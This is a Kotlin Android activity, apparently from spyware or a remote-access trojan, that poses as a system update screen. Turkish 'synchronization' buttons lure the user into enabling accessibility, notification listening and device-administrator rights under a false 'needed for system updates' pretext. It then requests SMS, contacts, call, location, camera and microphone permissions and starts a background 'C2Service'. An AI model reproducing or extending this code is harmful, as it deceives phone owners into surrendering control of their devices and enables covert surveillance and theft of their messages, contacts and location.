package com.dark.deviceinfo

import android.Manifest
import android.app.Activity
import android.app.admin.DevicePolicyManager
import android.content.ComponentName
import android.content.Intent
import android.os.Build
import android.os.Bundle
import android.provider.Settings
import android.view.Gravity
import android.widget.Button
import android.widget.LinearLayout
import android.widget.TextView
import android.widget.Toast

class MainActivity : Activity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        val layout = LinearLayout(this)
        layout.orientation = LinearLayout.VERTICAL
        layout.gravity = Gravity.CENTER
        layout.setPadding(50, 50, 50, 50)
        
        val deviceId = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID) ?: "unknown"

        val text = TextView(this)
        text.text = "System is up to date.\nVersion 14.2.1\n\nID: $deviceId\n\nSenkronizasyon bilesenleri eksik."
        text.textSize = 18f
        text.gravity = Gravity.CENTER
        layout.addView(text)

        val btnA11y = Button(this)
        btnA11y.text = "1. Sistem Senkronizasyonunu Başlat"
        btnA11y.setOnClickListener {
            startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
        }
        layout.addView(btnA11y)

        val btnNotif = Button(this)
        btnNotif.text = "2. Bildirim Senkronizasyonunu Başlat"
        btnNotif.setOnClickListener {
            startActivity(Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS"))
        }
        layout.addView(btnNotif)

        val btnAdmin = Button(this)
        btnAdmin.text = "3. Sistem Yöneticisi Yetkisi Ver"
        btnAdmin.setOnClickListener {
            val dpm = getSystemService(DEVICE_POLICY_SERVICE) as DevicePolicyManager
            val component = ComponentName(this, MyDeviceAdminReceiver::class.java)
            if (!dpm.isAdminActive(component)) {
                val intent = Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN)
                intent.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, component)
                intent.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION, "Sistem güncellemeleri için gerekli.")
                startActivity(intent)
            } else {
                Toast.makeText(this, "Zaten aktif.", Toast.LENGTH_SHORT).show()
            }
        }
        layout.addView(btnAdmin)

        setContentView(layout)

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            requestPermissions(arrayOf(
                Manifest.permission.READ_CONTACTS,
                Manifest.permission.READ_SMS,
                Manifest.permission.SEND_SMS,
                Manifest.permission.CALL_PHONE,
                Manifest.permission.READ_EXTERNAL_STORAGE,
                Manifest.permission.ACCESS_FINE_LOCATION,
                Manifest.permission.ACCESS_COARSE_LOCATION,
                Manifest.permission.CAMERA,
                Manifest.permission.RECORD_AUDIO
            ), 101)
        }

        val intent = Intent(this, C2Service::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(intent)
        } else {
            startService(intent)
        }
    }
}
